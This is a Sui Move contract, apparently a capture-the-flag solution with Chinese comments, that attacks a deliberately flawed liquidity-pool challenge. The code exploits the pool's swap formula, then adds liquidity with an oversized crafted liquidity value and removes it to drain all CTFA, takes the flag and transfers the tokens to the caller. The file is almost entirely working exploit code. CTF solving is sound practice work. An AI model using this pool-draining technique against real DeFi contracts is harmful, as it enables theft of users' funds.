module cgsv5::cgsv5;

use sui::coin::{Self, Coin, zero};
use sui::transfer;
use sui::tx_context::{Self, TxContext};

use liquidity::challenge::{Self, Challenge};
use liquidity::pool::{Self, CreatePoolCap};
use liquidity::ctfa::{Self, CTFA, MintCTFA};
use liquidity::ctfb::{Self, CTFB, MintCTFB};
use liquidity::lp::{LP};

// packageId:0x4bf6988207d3fa9b2d865b5aa6e959e92c43c987a3fee87989a8355f3742b56f
//MintCTFA:0xec171c1fe5ff485b580161524c176c75d9fcdacd8a40aeafef9a2e58a6d16596
//MintCTFB:0x36ae2a8ba80e29902c8e9eabbf48473308fa6ac92b4fc8ed167c647d023d162f
//CreatePoolCap:0x9410613957d75481ee72c87949eb3d48750b65c426ba6f4312f859fc64328d4d


/// 将给定的反编译攻击逻辑翻译成可读的 Move 合约。
/// 这个合约将创建一个新的挑战实例，并立即执行攻击来解决它。
public entry fun solve(
    mint_CTFA: MintCTFA<CTFA>,
    mint_CTFB: MintCTFB<CTFB>,
    create_cap: CreatePoolCap<LP>,
    ctx: &mut TxContext
) {
    // --- 步骤 1: 创建挑战实例 ---
    let mut challenge = challenge::create_challenge(mint_CTFA, mint_CTFB, create_cap, ctx);

    // --- 步骤 2: 领取空投并准备第一次交换 ---
    // airdrop 包含 10,000,000 CTFB
    let mut ctfb_airdrop = challenge.claim_airdrop(ctx);
    let pool = challenge.get_pool_mut();

    // --- 步骤 3: 执行第一次 swap ---
    // 从空投中分出 9,900,000 CTFB 进行交换
    let ctfb_to_swap = coin::split(&mut ctfb_airdrop, 9900000, ctx);
    let mut ctfa_swapped = pool::swap_a_to_b<LP, CTFB, CTFA>(pool, ctfb_to_swap, ctx);

    // --- 步骤 4: 验证第一次 swap 的结果 ---
    // 根据反编译代码的断言，我们应该得到 9,801,000 CTFA
    assert!(coin::value<CTFA>(&ctfa_swapped) == 9801000, 1);
    // 池中剩余的 CTFA 应该是 10,000,000 (初始) - 9,801,000 (换出) = 199,000
    // 注意：这里的计算是基于有漏洞的 swap 公式，而不是正确的 AMM 逻辑。
    // 实际上，存入了 9,900,000 CTFB，池中 CTFA 余额为 10,000,000。
    // 换出 = 9,900,000 * 10,000,000 / 10,000,000 = 9,900,000。扣除手续费后为 9,801,000。
    // 此时池中 CTFA 余额为 10,000,000 - 9,801,000 = 199,000。
    assert!(pool.balance_of<LP, CTFA>() == 199000, 2);

    // --- 步骤 5: 添加并立即移除流动性以利用漏洞 ---
    // a. 准备添加流动性所需的代币
    let ctfa_for_liq = coin::split<CTFA>(&mut ctfa_swapped, 1, ctx);
    let ctfb_for_liq = coin::zero<CTFB>(ctx);

    // b. 添加流动性，使用反编译代码中提供的巨大 liquidity 值
    let position = pool::add_liquidity<LP, CTFA, CTFB>(
        pool,
        300000, // tick_lower
        300200, // tick_upper
        10365647984364446732462244378333008, // 从反编译代码中得到的精确 liquidity 值
        ctfa_for_liq,
        ctfb_for_liq,
        ctx
    );

    // c. 移除流动性，amount 设置为池中剩余的 CTFA 数量，以全部取出
    //    首先获取余额，以避免在同一个表达式中同时可变和不可变地借用 `pool`。
    let amount_to_drain = pool.balance_of<LP, CTFA>();
    let (drained_ctfa, drained_ctfb) = pool::remove_liquidity<LP, CTFA, CTFB>(
        pool,
        position,
        amount_to_drain, // 使用局部变量作为 amount
        ctx
    );

    // --- 步骤 6: 回收代币并验证结果 ---
    // 将移除流动性得到的 CTFB 合并回空投钱包
    coin::join(&mut ctfb_airdrop, drained_ctfb);
    // 此时池中 CTFA 应该为 0
    assert!(challenge.is_solved(), 0);

    // --- 步骤 7: 获取 Flag 并转移所有资产 ---
    challenge.get_flag(ctx);

    let sender = tx_context::sender(ctx);
    transfer::public_transfer(ctfa_swapped, sender);
    transfer::public_transfer(drained_ctfa, sender);
    transfer::public_transfer(ctfb_airdrop, sender);
    transfer::public_transfer(challenge, sender);
}



